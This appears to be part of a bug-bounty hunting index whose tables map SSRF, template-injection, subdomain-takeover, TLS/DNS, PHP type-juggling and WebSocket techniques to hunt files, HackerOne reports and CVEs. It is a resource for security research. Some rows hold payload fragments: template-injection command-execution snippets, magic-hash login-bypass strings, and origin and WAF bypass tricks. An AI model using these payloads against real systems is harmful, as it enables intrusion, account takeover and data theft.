| Grafana Image Renderer | open redirect → plugin → stored XSS → full-read SSRF | hunt-ssrf.md → Disclosed Report Citations | CVE-2025-4123, H1 #3286945 |
| Jolokia JMX → JVM-agent RCE | SSRF → internal Jolokia jvmtiAgentLoad | hunt-ssrf.md → Disclosed Report Citations | H1 #1547877 |
| K8s StorageClass resturl | # fragment strips /volumes; 302 POST→GET; CRLF smuggling | hunt-ssrf.md → Disclosed Report Citations | H1 #776017 |
| K8s admission webhook url | apiserver follows 302; klog verbose dumps body | hunt-ssrf.md → Disclosed Report Citations | H1 #941178 |
| Slack bare IPv6 [::] | blocklist bypass reaches all-interface services | hunt-ssrf.md → Disclosed Report Citations | H1 #61312 |
| libcurl custom-header CRLF | header persists across redirects → smuggling | hunt-ssrf.md → Disclosed Report Citations | H1 #3484431 |
| NAT64 local-use prefix | ssrf_filter gem misses 64:ff9b:1::/48 | hunt-ssrf.md → Disclosed Report Citations | H1 #3634400, RFC 6052 |
| Nextcloud SMTP host-state oracle | distinct hints per host/network state | hunt-ssrf.md → Disclosed Report Citations | H1 #222667 |
| Lichess players= masked param | semantically harmless param → ws.url().get() | hunt-ssrf.md → Disclosed Report Citations | H1 #3165242 |
| List-Unsubscribe header fetch | webmail server-fetches RFC 2369 URI on unsubscribe click | hunt-ssrf.md → Disclosed Report Citations | H1 #2902856, CVE-2025-68673 |
| PostHog test-vs-save SSRF chain | test endpoint validates, worker follows redirects → ClickHouse | hunt-ssrf.md → Disclosed Report Citations | ZDI-25-097, ZDI-25-096, CVE-2024-9710 |
| GraphQL resolver URL arg | allTicks(source:) blind GET SSRF | hunt-ssrf.md → Disclosed Report Citations | H1 #1864188 |
| Absolute-URI request-line SSRF | no Host header; port scan via 503 vs Timeout | hunt-ssrf.md → Disclosed Report Citations | H1 #207477 |
| Shopify SDK port re-parse | port: '@127.0.0.1/?' hijacks OAuth request_token host | hunt-ssrf.md → Disclosed Report Citations | H1 #423437 |
| HTML/SVG upload iframe file:// | server renders uploaded file; iframe src=file:// | hunt-ssrf.md → Disclosed Report Citations | H1 #746541 |
| carrierwave remote_*_url | remote attachment URL seed attributes | hunt-ssrf.md → Disclosed Report Citations | H1 #826361 |
| Elastic fleet synthetic monitor | ?url= WARNING vs FAILURE structured oracle | hunt-ssrf.md → Disclosed Report Citations | H1 #1300585 |
| Moodle upstream-response error embed | fetch failure embeds entire raw response in JSON error | hunt-ssrf.md → Disclosed Report Citations | H1 #1691501 |
| Instacart banner-in-error | wrong status line reflects SSH banner | hunt-ssrf.md → Disclosed Report Citations | H1 #158016 |

## SSTI

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Universal math probes | {{7*7}}/${7*7}/<%= 7*7 %>/#{7*7}/*{7*7} fingerprint | hunt-ssti.md → Payload & Detection Patterns | - |
| Jinja2 vs Twig disambiguation | {{7*'7'}} → 7777777 (Jinja2) vs 49 (Twig) | hunt-ssti.md → Payload & Detection Patterns | - |
| Engine fingerprint table | cross-engine math/config/_self response matrix | hunt-ssti.md → Payload & Detection Patterns | - |
| Node prototype probes | {{this}}/[Object Object]; math not evaluated | hunt-ssti.md → Payload & Detection Patterns | H1 #423541 |
| Jinja2 class-walker RCE | __subclasses__()[N] subprocess.Popen index | hunt-ssti.md → Payload & Detection Patterns | - |
| Jinja2 WAF bypass attr/filter | request\|attr('application')\|__globals__, lipsum/namespace globals | hunt-ssti.md → Payload & Detection Patterns | - |
| Twig registerUndefinedFilterCallback | _self.env filter callback → exec/sort/map system | hunt-ssti.md → Payload & Detection Patterns | CVE-2022-23614 |
| Freemarker Execute/Runtime | freemarker.template.utility.Execute?new() / T(Runtime) | hunt-ssti.md → Payload & Detection Patterns | - |
| Velocity class.inspect | $class.inspect("java.lang.Runtime").getRuntime().exec | hunt-ssti.md → Payload & Detection Patterns | - |
| ERB system/backticks | <%= system("id") %>, <%= `id` %> | hunt-ssti.md → Payload & Detection Patterns | - |
| Rails render inline sink | render inline: params[:content] GET-reachable ERB | hunt-ssti.md → Payload & Detection Patterns | H1 #942103 |
| Mako self.__init__.__globals__ | ${self.__init__.__globals__['os'].popen} | hunt-ssti.md → Payload & Detection Patterns | - |
| Thymeleaf template-name control | attacker controls template/fragment param not just value | hunt-ssti.md → Payload & Detection Patterns | - |
| Smarty {php} block RCE | {php}echo shell_exec('id');{/php} | hunt-ssti.md → Payload & Detection Patterns | H1 #164224 |
| lodash _.template RCE | string-concat-then-compile; escapeHTML doesn't help | hunt-ssti.md → Payload & Detection Patterns | H1 #904672 |
| Handlebars constructor RCE | this.constructor.constructor('return process')() | hunt-ssti.md → Payload & Detection Patterns | - |
| EJS RCE | <%= global.process.mainModule.require %>, | hunt-ssti.md → Payload & Detection Patterns | - |
| Error-based SSTI | verbose errors reflect output via getattr/include/fopen | hunt-ssti.md → Error-Based SSTI | Korchagin |
| (1/0).zxy.zxy generic detect | division-by-zero + property-of-undefined language oracle | hunt-ssti.md → Error-Based SSTI | Korchagin |
| Python include/getattr exfil | No such file: 49 reflects command output in error | hunt-ssti.md → Error-Based SSTI | Korchagin |
| PHP call_user_func/shell_exec | fatal error renders output; system() first-line limit | hunt-ssti.md → Error-Based SSTI | Korchagin |
| SpEL/OGNL string-to-number | "".getClass().forName Integer.valueOf / OUTPUT/0 | hunt-ssti.md → Error-Based SSTI | Korchagin |
| Freemarker ?new() reflect | ${ OUTPUT?new() } nonexistent class error | hunt-ssti.md → Error-Based SSTI | Korchagin |
| Velocity #include(OUTPUT) | nonexistent include reflects output | hunt-ssti.md → Error-Based SSTI | Korchagin |
| Ruby File.read(OUTPUT) | nonexistent file error reflects output | hunt-ssti.md → Error-Based SSTI | Korchagin |
| Node require/""[x][OUTPUT] | nonexistent module / property-of-undefined | hunt-ssti.md → Error-Based SSTI | Korchagin |
| Elixir list[OUTPUT]/System.shell | string-instead-of-atom index / shell exit | hunt-ssti.md → Error-Based SSTI | Korchagin |
| Boolean error-based blind | 200 vs 500 conditional error as oracle; no time delays | hunt-ssti.md → Boolean Error-Based Blind SSTI | Korchagin |
| Python 1/(boolean) oracle | True=1 no error, False=0 div-by-zero | hunt-ssti.md → Boolean Error-Based Blind SSTI | Korchagin |
| PHP Twig sort('system') marker | shell_exec marker SSTIMAP on success branch | hunt-ssti.md → Boolean Error-Based Blind SSTI | CVE-2022-23614 |
| OGNL type-conversion paren trap | once string in scope, later ints coerce; parenthesize arithmetic | hunt-ssti.md → Boolean Error-Based Blind SSTI | Korchagin |
| Velocity #include pair | #if(true)#include("Y:/A:/false") vs false branch | hunt-ssti.md → Boolean Error-Based Blind SSTI | Korchagin |
| Node undefined attribute oracle | [""][0+!(…)]["length"] (JS NaN breaks div-oracle) | hunt-ssti.md → Boolean Error-Based Blind SSTI | Korchagin |
| Async email-renderer SSTI | {{7*7}} in Name → 49 in welcome-email subject, never on-page | hunt-ssti.md → Disclosed Report Citations | H1 #1104349 |
| Smarty invite-email firstname | firstname/lastname/nickname → invite email; {php} file read | hunt-ssti.md → Disclosed Report Citations | H1 #164224 |
| expr-eval math-tag RCE | Discord bot constructor; require() error carries cmd output | hunt-ssti.md → Disclosed Report Citations | CVE-2025-13204 |
| JSONPath Plus function-ctor | extended condition syntax; Error-Based all contexts | hunt-ssti.md → Disclosed Report Citations | CVE-2025-1302 |
| Twig sandbox sort bypass | \|sort PHP function name; bit-by-bit blind extraction | hunt-ssti.md → Disclosed Report Citations | CVE-2022-23614 |
| Dust.JS eval if-cond | @if cond=… eval(); context.global result access | hunt-ssti.md → Disclosed Report Citations | - |
| curl CLI globbing false positive | shell/CLI {…} error ≠ template; require server reflection | hunt-ssti.md → Disclosed Report Citations | H1 #3584149 |
| lipsum/namespace sandbox escape | SandboxedEnvironment blocks __class__/__mro__; lipsum.__globals__ bypass | hunt-ssti.md → Bypass Techniques | - |
| {% block / {% set WAF bypass | {{ }} filtered → {%print %}, attr concat, hex T(j\u0061va) | hunt-ssti.md → Bypass Techniques | - |
| request.args string smuggling | quotes blocked → ?c=os via request.args.c | hunt-ssti.md → Bypass Techniques | - |
| user-input concat into template strings | .format()/f-string build; user field also in {{}} | hunt-ssti.md → Common Root Causes | - |
| CMS preview/render feature | preview endpoint runs full template pipeline on user content | hunt-ssti.md → Common Root Causes | - |
| PDF/invoice generator sink | wkhtmltopdf/Puppeteer/JasperReports via template | hunt-ssti.md → Common Root Causes | - |
| Error-page URL reflection | custom 404/500 reflects path/param through engine | hunt-ssti.md → Common Root Causes | - |
| Search highlight term eval | results page templates search term unescaped | hunt-ssti.md → Common Root Causes | - |
| template-function library sink | _.template, render inline:, ejs.render, Handlebars compile | hunt-ssti.md → Common Root Causes | H1 #904672, #942103 |

## Subdomain

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Provider CNAME fingerprint sweep | CNAME to github/gitlab/heroku/s3/zendesk/etc + NXDOMAIN | hunt-subdomain.md → Attack Surface Signals | - |
| Unregistered-TLD CNAME claim | CNAME target TLD absent from IANA list | hunt-subdomain.md → Attack Surface Signals | H1 #1312365 |
| CloudFront BAD_REQUEST signal | CNAME to *.cloudfront.net, no distribution attached | hunt-subdomain.md → Attack Surface Signals | H1 #352869 |
| Azure trafficmanager→cloudapp chain | CNAME chain *.trafficmanager.net → *.cloudapp.azure.com unregistered | hunt-subdomain.md → Attack Surface Signals | H1 #325336 |
| AWS ELB pre-dash name re-issue | NXDOMAIN on *.elb.amazonaws.com; create ALB same region | hunt-subdomain.md → Step-by-Step Hunting Methodology | H1 #1390782, #2552243 |
| S3 bucket region-mismatch re-claim | create-bucket in CNAME-endpoint region; enable website hosting | hunt-subdomain.md → Step-by-Step Hunting Methodology | H1 #121461, #173412 |
| Azure Traffic Manager pre-check | check-availability API returns available:true → register profile | hunt-subdomain.md → Step-by-Step Hunting Methodology | H1 #484420 |
| GitLab Pages no-verification claim | no OOB ownership check; 7-day grace before disable | hunt-subdomain.md → Step-by-Step Hunting Methodology | H1 #2523654, #2523677 |
| TIBCO Mashery portal claim | Server: Mashery Proxy header; add-own-domain no ownership check | hunt-subdomain.md → Step-by-Step Hunting Methodology | H1 #275714 |
| Trailing-dot claim bypass | GitBook/AWS custom-domain ownership validator misses trailing dot | hunt-subdomain.md → Bypass Techniques | H1 #223625, #175070 |
| Unbounce sibling-param iteration | page[domain]→page[url]→/url endpoint retest after each fix | hunt-subdomain.md → Bypass Techniques | H1 #202767, #209004, #217358, #220002 |
| PaaS wildcard domain claim | exact name taken → claim *.<domain> in domains list | hunt-subdomain.md → Bypass Techniques | H1 #148770 |
| CSP freetls.fastly.net claim | target CSP allowlists *.freetls.fastly.net; any Fastly account can create host | hunt-subdomain.md → Bypass Techniques | H1 #716677 |
| CAA as limiting not defeating control | CAA blocks TLS proof but not takeover/HTTP control | hunt-subdomain.md → Bypass Techniques | H1 #2899858 |
| NS-delegation hosted-zone re-claim | registrar lists provider NS; zone deleted → re-create zone | hunt-subdomain.md → Step-by-Step Hunting Methodology | H1 #1226891, #746000, #794382 |
| CloudFront SSO cookie-domain theft | claim + Secure domain=.parent cookie exfil → ATO | hunt-subdomain.md → Real Impact Examples | H1 #172137 |
| Uber _csid CSRF-state relay | CloudFront takeover + shared _csid cookie + login-URL relay | hunt-subdomain.md → Real Impact Examples | H1 #219205 |
| EC2 A-record IP re-issue | bare A to terminated instance; IP back in pool; relaunch same IP | hunt-subdomain.md → Disclosed Report Citations | H1 #1179193, #1180697, #1182864, #1197013, #1296366 |
| EC2 public-DNS CNAME SAN leak | CNAME to ec2-<ip>-<region>.compute.amazonaws.com; SSLEnum cert SANs foreign hosts | hunt-subdomain.md → Disclosed Report Citations | H1 #1294492 |
| S3 NoSuchBucket fingerprint | full body <Code>NoSuchBucket</Code>; PermanentRedirect leaks bucket name | hunt-subdomain.md → Disclosed Report Citations | H1 #173412, #1297689 |
| S3 takeover→stored XSS | claim bucket, host XSS PoC on parent brand domain | hunt-subdomain.md → Disclosed Report Citations | H1 #207576, #779442 |
| Azure UNC/hash capture impact | post-takeover Responder-style UNC capture on claimed cloudapp | hunt-subdomain.md → Disclosed Report Citations | H1 #380158 |
| HubSpot dual-chain claim | parent-cookie bleed AND CORS allowlist on same host | hunt-subdomain.md → Disclosed Report Citations | H1 #335330 |
| Fastly unknown-domain string | "Fastly error: unknown domain"; ignore shared-edge hostnames | hunt-subdomain.md → Disclosed Report Citations | H1 #165309 |
| Fastly registry supply-chain signal | registry.nodejs.org Fastly takeover; >300 npm-package requests | hunt-subdomain.md → Disclosed Report Citations | H1 #340580 |
| Ghost TLS auto-pass claim | Ghost PRO slug + custom domain; existing CNAME passes validation | hunt-subdomain.md → Disclosed Report Citations | H1 #368119 |
| SendGrid inbound/outbound claim | email.smule.com; email-send/inbound-receive on brand domain | hunt-subdomain.md → Disclosed Report Citations | H1 #2567048 |
| Divested-brand Kajabi claim | course.oberlo.com post-acquisition DNS not cleaned | hunt-subdomain.md → Common Root Causes | H1 #1690951 |
| Wix acquisition-domain claim | www118.wixdns.net chain; premium custom domain | hunt-subdomain.md → Disclosed Report Citations | H1 #1256389 |
| Squarespace Domain Not Claimed | exact string; claim path "use a domain I own" | hunt-subdomain.md → Disclosed Report Citations | H1 #1717626 |
| Acquia Web Site Not Found | claim via Acquia Network console (paid-hosting barrier) | hunt-subdomain.md → Disclosed Report Citations | H1 #874482 |
| Uberflip non-hub domain error | claim = hub account + host-map custom domain | hunt-subdomain.md → Disclosed Report Citations | H1 #863551 |
| Statuspage.io claim | status./stats. high-value; free status-page name claim | hunt-subdomain.md → Disclosed Report Citations | H1 #49663 |
| UptimeRobot status claim | redirect.feedpress.me / stats.uptimerobot.com; free account | hunt-subdomain.md → Disclosed Report Citations | H1 #737695, #195350 |
| Tumblr domains.tumblr.com claim | register blog + set custom domain to dangling host | hunt-subdomain.md → Disclosed Report Citations | H1 #113869, #171942 |
| Google ghs.google.com claim | claim in hosted-apps/Sites registration | hunt-subdomain.md → Disclosed Report Citations | H1 #181665 |
| Vercel cname.vercel-dns.com claim | free project + add domain; crypto-DEX phishing | hunt-subdomain.md → Disclosed Report Citations | H1 #1487793 |
| Netlify Host-header PoC claim | curl -H Host: <name>.netlify.app; claim in portal | hunt-subdomain.md → Disclosed Report Citations | H1 #2188240 |
| GitHub Pages acquisition org claim | org page unclaimed after acquisition | hunt-subdomain.md → Disclosed Report Citations | H1 #392785, #1429148 |
| Dyn hosted-host residual claim | CNAME name must exist as Dyn host; claim on Dyn end | hunt-subdomain.md → Disclosed Report Citations | H1 #119220 |
| Webflow Basic-tier claim | proxy-ssl.webflow.com; Basic paid plan custom domain | hunt-subdomain.md → Disclosed Report Citations | H1 #952166, #953719 |
| large-cookie DoS escalation | claimed host ~100kb cookies on sibling via tracking pixel | hunt-subdomain.md → Disclosed Report Citations | H1 #2899858 |
| Service-offboarding-without-DNS-cleanup | third-party app removed; CNAME retained forever | hunt-subdomain.md → Common Root Causes | H1 #172698 |
| Staging/preview abandoned post-launch | course./new./preview./beta. forgotten after campaign | hunt-subdomain.md → Common Root Causes | H1 #172698 |
| CDN misconfig no origin validation | Fastly/CloudFront/GitLab Pages/Ghost/GitBook no-verify claim | hunt-subdomain.md → Common Root Causes | H1 #145224, #210188, #352869 |
| Cloud resource name FCFS re-issue | EC2/ELB/Azure cloudapp/trafficmanager released then re-issuable | hunt-subdomain.md → Common Root Causes | H1 #1179193, #1390782, #380158 |
| wildcard DNS PaaS claim | *.target.com → any unclaimed subdomain claimable | hunt-subdomain.md → Common Root Causes | H1 #148770 |

## TLS Network

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Missing HSTS header + HTTP 200 | Absent Strict-Transport-Security; http:// returns 200 not 301 | hunt-tls-network.md → Attack Surface Signals | H1 #158186, #26763 |
| Login form posts over http:// | credential form with no HSTS preload coverage | hunt-tls-network.md → Attack Surface Signals | H1 #158186 |
| Weak cipher / legacy protocol scan | SSLv3/TLS1.0, RC4/3DES/CBC, 1024-bit DHE | hunt-tls-network.md → Attack Surface Signals | CVE-2014-3566, CVE-2015-4000, CVE-2015-2808 |
| Expired / mismatched cert | notAfter in past, CN/SAN mismatch, self-signed in prod | hunt-tls-network.md → Attack Surface Signals | H1 #1344951, #1341142 |
| TLS1.3 session-ticket mTLS bypass | ssl_verify_client on default vhost; resume ticket from permissive vhost | hunt-tls-network.md → Step-by-Step Hunting Methodology | CVE-2025-23419, H1 #2978267 |
| Email-auth record absence | no v=spf1, SPF ~all/?all, no _dmarc, DMARC p=none | hunt-tls-network.md → Attack Surface Signals | H1 #1198439, #117159 |
| Open AXFR zone transfer | dig @ns AXFR returns full zone; internal hostnames/RFC1918 IPs | hunt-tls-network.md → Attack Surface Signals | CVE-1999-0532 |
| Dangling CNAME takeover | CNAME to third-party host + 404/"not claimed" page | hunt-tls-network.md → Attack Surface Signals | H1 #325336, #1226891 |
| Missing CAA record | dig CAA empty; misissuance by any CA | hunt-tls-network.md → Attack Surface Signals | H1 #410245, #129992 |
| Dangling NS / deleted hosted zone | NS at provider, zone deleted → SERVFAIL; recreate zone | hunt-tls-network.md → Attack Surface Signals | H1 #1226891 |
| Resumable ticket cross-vhost auth | ticket from vhost A authenticates at privileged vhost B | hunt-tls-network.md → Step-by-Step Hunting Methodology | CVE-2025-23419 |
| curl client-cert redirect carry-over | host A 302→host B; curl re-presents cert without --location-trusted | hunt-tls-network.md → Payload & Detection Patterns | H1 #3749428 |
| Connection-pool identity bleed | two easy handles share cache; wrong private key reuses mTLS session | hunt-tls-network.md → Payload & Detection Patterns | H1 #3735180 |
| EKU confusion clientAuth-as-server | clientAuth-only cert presented as server cert (GnuTLS curl) | hunt-tls-network.md → Payload & Detection Patterns | H1 #3752567 |
| HAProxy mTLS context smuggling | connection reuse → IP spoof + mTLS context bleed | hunt-tls-network.md → Payload & Detection Patterns | H1 #3475613 |
| Stale SPF include takeover | victim SPF includes spf.mandrillapp.com → register Mandrill | hunt-tls-network.md → Bypass Techniques | H1 #117097 |
| SPF 10-lookup fail-open | include: chain exceeds 10-lookup limit; fail open | hunt-tls-network.md → Bypass Techniques | - |
| HSTS preload bypass on old browsers | older Safari without preload list; sslstrip first-visit | hunt-tls-network.md → Bypass Techniques | H1 #158186 |
| VERIFYPEER=0 hostname skip | curl VERIFYPEER=0 disables hostname verification | hunt-tls-network.md → Disclosed Report Citations | CVE-2013-4545, CVE-2013-6422, H1 #3826199 |
| FTP connection reuse wrong creds | libcurl FTP reuse carries wrong credentials | hunt-tls-network.md → Disclosed Report Citations | CVE-2023-27535 |
| DNSSEC KeyTrap CPU exhaustion | DNSSEC key processing DoS | hunt-tls-network.md → Disclosed Report Citations | CVE-2023-50387 |
| glibc getaddrinfo overflow | DNS response buffer overflow in resolver | hunt-tls-network.md → Disclosed Report Citations | CVE-2015-7547 |
| POODLE SSLv3 CBC padding oracle | SSLv3 negotiated on login surface | hunt-tls-network.md → Disclosed Report Citations | CVE-2014-3566, H1 #220116, #116360 |
| OpenSSL CCS Injection | ChangeCipherSpec state-machine flaw | hunt-tls-network.md → Disclosed Report Citations | CVE-2014-0224 |
| LOGJAM export-DH downgrade | export-grade DHE negotiated | hunt-tls-network.md → Disclosed Report Citations | CVE-2015-4000, H1 #76303 |
| RC4 bias plaintext recovery | RC4 suite negotiated | hunt-tls-network.md → Disclosed Report Citations | CVE-2015-2808 |
| CAA rechecking incident | Let's Encrypt CAA recheck gap; unauthorized issuer | hunt-tls-network.md → Disclosed Report Citations | H1 #813279 |
| DNSSEC misconfig | DNSSEC validation failure / misconfiguration | hunt-tls-network.md → Disclosed Report Citations | H1 #169704 |
| DNS cache poisoning | cache-poisoning via DNS response spoofing | hunt-tls-network.md → Disclosed Report Citations | H1 #487 |
| DNS localhost→127.0.0.1 same-site | localhost record resolves to 127.0.0.1; same-site confusion | hunt-tls-network.md → Disclosed Report Citations | H1 #1509 |
| SSL cert not validated on register | provider registration accepts invalid cert | hunt-tls-network.md → Disclosed Report Citations | H1 #903424 |
| Email spoofing PoC via swaks | forged From: mail delivered; SPF/DKIM/DMARC fail to reject | hunt-tls-network.md → Payload & Detection Patterns | H1 #1198439, #117097 |
| Brandpad / Squarespace takeover | subdomain CNAME to brandpad.io / Squarespace unclaimed | hunt-tls-network.md → Disclosed Report Citations | H1 #1474784, #1717626 |
| Uber dangling AWS takeover | subdomain takeover on dangling AWS record | hunt-tls-network.md → Disclosed Report Citations | H1 #707748 |
| Unbounce takeover | CNAME to unbouncepages.com unclaimed | hunt-tls-network.md → Disclosed Report Citations | H1 #202767 |
| Zomato Tumblr takeover | engineering.zomato.com → domains.tumblr.com | hunt-tls-network.md → Disclosed Report Citations | H1 #113869 |
| Yelp S3 bucket takeover | delivery.yelp.com S3 bucket unclaimed | hunt-tls-network.md → Disclosed Report Citations | H1 #1715538 |
| Expired SSL cert credential theft | expired cert on login surface; browser warning click-through | hunt-tls-network.md → Disclosed Report Citations | H1 #1344951 |
| Missing HSTS on new accounts | HSTS not enabled on newly provisioned accounts | hunt-tls-network.md → Disclosed Report Citations | H1 #26763, #7969 |

## Type Juggling

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Magic-hash auth bypass | stored hash matches ^0+[eE]\d+$; login with different magic-hash | hunt-type-juggling.md → Crown Jewel Targets | CVE-2025-47776, CVE-2025-15586, CVE-2025-48952, CVE-2023-53894 |
| MD5 magic-hash table | 240610708→0e46…, QNKCDZO→0e83…, QLTHNDT, PJNPDWY, NWWKITQ, aabg7XSs | hunt-type-juggling.md → Payload & Detection Patterns | CVE-2025-47776 |
| SHA-1 magic-hash table | 10932435112, aaroZmOk, aaK1STfY, aaO8zKZF | hunt-type-juggling.md → Payload & Detection Patterns | - |
| SHA-256 magic-hash table | 34250003024812→0e46…, TyNOQHUS→0e66… | hunt-type-juggling.md → Payload & Detection Patterns | CVE-2025-48952 |
| Signature/HMAC 0e brute | sig=0 fixed; loop nonce/timestamp until server MAC == 0e\d+ | hunt-type-juggling.md → Crown Jewel Targets | H1 #86022 |
| strcmp array bypass | token[]=x → strcmp returns NULL; NULL == 0 → true (PHP < 8.0) | hunt-type-juggling.md → Payload & Detection Patterns | - |
| JSON bool/null type trap | {"password": true} → true == "non-empty" (all versions) | hunt-type-juggling.md → Payload & Detection Patterns | - |
| JSON 0/null type trap | {"password": 0} / null / [] satisfies string comparison | hunt-type-juggling.md → Payload & Detection Patterns | - |
| Serialized cookie re-type | base64-decode → change a:/s: to i:/b: → replay | hunt-type-juggling.md → Bypass Techniques | H1 #202774 |
| MD5 == $stored auth bypass | loose comparison on md5($pass) == $stored | hunt-type-juggling.md → Real Impact Examples | CVE-2025-47776 |
| Autologin != cookie bypass | md5(...)!= $old_encpass on cookie validation | hunt-type-juggling.md → Real Impact Examples | H1 #1081986, CVE-2021-26600 |
| ExpressionEngine cookie juggling → RCE | md5($payload.$key)==$signature → unserialize → SQLi | hunt-type-juggling.md → Real Impact Examples | H1 #202774, CVE-2017-0897 |
| phpFileManager juggling → upload RCE | loose hash comparison bypasses login → file upload | hunt-type-juggling.md → Real Impact Examples | CVE-2023-53894 |
| OGP-Website API-token juggling | md5($_POST['upassword'])==$users_passwd; API tokens minted | hunt-type-juggling.md → Real Impact Examples | CVE-2025-15586 |
| Phabricator CSRF/HMAC type juggling | validateCSRFToken $token==$valid; verifyMessage hash_hmac==$sig | hunt-type-juggling.md → Disclosed Report Citations | H1 #86022 |
| ImpressCMS autologin != bypass | plugins/preloads/autologin.php loose != on MD5 | hunt-type-juggling.md → Disclosed Report Citations | H1 #1081986, CVE-2021-26600 |
| ExpressionEngine weak signing secret | sha1(uniqid(mt_rand())) escalates juggling to unauth RCE | hunt-type-juggling.md → Disclosed Report Citations | H1 #215890, CVE-2017-0897 |
| NetAlertX SHA-256 magic hash | SHA-256 0e hashes authenticate | hunt-type-juggling.md → Disclosed Report Citations | CVE-2025-48952 |
| WP All Export loose token check | security-token bypass → PII export download | hunt-type-juggling.md → Disclosed Report Citations | CVE-2026-1582 |
| Loose ==/!= on credentials | == / != instead of === / hash_equals() on md5/sha1/hash | hunt-type-juggling.md → Common Root Causes | H1 #86022, #1081986 |
| Magic hash in stored value | stored hash begins 0e; ~1/3.4e8 per MD5 | hunt-type-juggling.md → Common Root Causes | CVE-2025-47776, CVE-2025-48952, CVE-2025-15586 |
| No type validation on json_decode/unserialize | attacker chooses int/bool/null/array types | hunt-type-juggling.md → Common Root Causes | - |
| strcmp/in_array without strict | array input → strcmp NULL; in_array loose by default | hunt-type-juggling.md → Common Root Causes | - |
| Weak uniqid/mt_rand secrets | predictable signing secret escalates juggling | hunt-type-juggling.md → Common Root Causes | H1 #215890 |

## WebSocket

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| CSWSH Origin not validated | cookie auth + SameSite=None + no Origin check on upgrade | hunt-websocket.md → Crown Jewel Targets | CWE-1385, H1 #535436 |
| Origin bypass ladder | Origin: null / substring / punycode / trailing dot / @ / port / scheme | hunt-websocket.md → Payload & Detection Patterns | H1 #931197 |
| Socket.IO backtick/$ origin bypass | io.origins() regex bypass via backticks and $ | hunt-websocket.md → Bypass Techniques | CVE-2020-28481, H1 #931197 |
| uncurl substring Origin bypass | Contains(origin, "target.com") accepts evil.target.com | hunt-websocket.md → Bypass Techniques | CVE-2018-6651 |
| SameSite=Lax same-site CSWSH | SameSite is eTLD+1-scoped; sibling subdomain still sends cookie | hunt-websocket.md → Bypass Techniques | - |
| PNA does not block CSWSH | Private Network Access uses CORS preflight; WS has none | hunt-websocket.md → Attack Surface Signals | - |
| Firefox TCP blocks SameSite=None | Total Cookie Protection partitions cookies; user-disableable | hunt-websocket.md → Attack Surface Signals | - |
| No auth at all on handshake | upgrade succeeds with no cookie and no token | hunt-websocket.md → Step-by-Step Hunting Methodology | H1 #862835 |
| Token in query/subprotocol unbound | token in Sec-WebSocket-Protocol or first frame, not session-bound | hunt-websocket.md → Step-by-Step Hunting Methodology | - |
| Event-type registration bypass | no-permission account subscribes to conversation events | hunt-websocket.md → Real Impact Examples | H1 #1023669 |
| Per-event IDOR over WS | replace channel/room/user/_id in frame; no membership check | hunt-websocket.md → Step-by-Step Hunting Methodology | H1 #854439 |
| Broadcast to all connected clients | server mirrors every frame without room-membership check | hunt-websocket.md → Common Root Causes | H1 #1639600 |
| Local socket server RCE | localhost WS server, no Origin check, Electron nodeIntegration | hunt-websocket.md → Real Impact Examples | H1 #873614, CVE-2021-43907 |
| VS Code WSL local WS RCE | WSL server on 0.0.0.0, no Origin, guessable token | hunt-websocket.md → Real Impact Examples | CVE-2021-43907 |
| PlayStation Now AGL shell RCE | ws://localhost:1235 no Origin; AGL loads attacker URL | hunt-websocket.md → Real Impact Examples | H1 #873614 |
| Slack hashed-password broadcast | Shared Invite Link event pushes salted hash to all members | hunt-websocket.md → Real Impact Examples | H1 #1639600 |
| Spring STOMP RCE | crafted STOMP message → broker expression injection | hunt-websocket.md → Real Impact Examples | CVE-2018-1270 |
| SQLi over WS | DocID param on SockJS/WebSocket API | hunt-websocket.md → Real Impact Examples | H1 #854439 |
| GraphQL introspection over unauth WS | introspection query on unauthenticated WebSocket | hunt-websocket.md → Disclosed Report Citations | H1 #862835 |
| SSRF via WS SVG | xlink:href through logo-generation WebSocket | hunt-websocket.md → Disclosed Report Citations | H1 #409701 |
| WS frame XSS | chat/DOM render unsanitized frames | hunt-websocket.md → Disclosed Report Citations | H1 #2541027 |
| Uber Mattermost CSWSH | websockets don't check Origin; critical info leak | hunt-websocket.md → Disclosed Report Citations | H1 #201326 |
| Stripo CSWSH XSRF theft | Cross-Site WebSocket Hijacking steals XSRF token | hunt-websocket.md → Disclosed Report Citations | H1 #915541 |
| Coda docs CSWSH | no Origin check on Coda docs websocket; full-duplex read/write | hunt-websocket.md → Disclosed Report Citations | H1 #535436 |
| LogRhythm CSWSH → command exec | web console accepts WebSocket from any origin | hunt-websocket.md → Disclosed Report Citations | CVE-2020-25095 |
| socket.io default allow-all origins | all origins whitelisted by default; CSWSH/CSRF | hunt-websocket.md → Disclosed Report Citations | CVE-2020-28481 |
| libcurl WS handshake accept skip | accepts any Sec-WebSocket-Accept; MITM on ws:// | hunt-websocket.md → Disclosed Report Citations | H1 #3474865 |
| libcurl predictable client mask | static mask; proxy cache poisoning over ws:// | hunt-websocket.md → Disclosed Report Citations | CVE-2025-10148 |
| libcurl WS PING infinite loop | crafted PING → infinite busy loop DoS | hunt-websocket.md → Disclosed Report Citations | CVE-2025-5399, H1 #3168039 |
| libcurl auto-PONG OOM | remote PING flood grows memory to OOM | hunt-websocket.md → Disclosed Report Citations | CVE-2026-11586, H1 #3788931 |
| Slack xoxs-token re-steal | postMessage + WS reconnect steals live tokens | hunt-websocket.md → Disclosed Report Citations | H1 #207170 |
| WS-to-HTTP smuggling | HTTP/2 CONNECT or Upgrade passthrough boundary confusion | hunt-websocket.md → Bypass Techniques | - |
| Origin allowlist not validated | CheckOrigin returns true; socket.io default allow-all | hunt-websocket.md → Common Root Causes | CWE-1385, CWE-346 |
| Session-cookie-only auth on WS | bearer token optional/URL-only; no per-message auth | hunt-websocket.md → Common Root Causes | - |
| Subprotocol/first-frame credential trust | Sec-WebSocket-Protocol token sent before Origin checks | hunt-websocket.md → Common Root Causes | - |
| No rate limiting on WS | unbounded connections/messages/frame sizes | hunt-websocket.md → Common Root Causes | CVE-2025-5399, CVE-2026-11586 |

## XS-Leak

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Image-load onload/onerror oracle | state-dependent 2xx vs 4xx on cookie-auth images | hunt-xs-leak.md → Payload & Detection Patterns | H1 #329957 |
| Script/object/embed error-event oracle | script tag load/error fires per state | hunt-xs-leak.md → Payload & Detection Patterns | H1 #505424 |
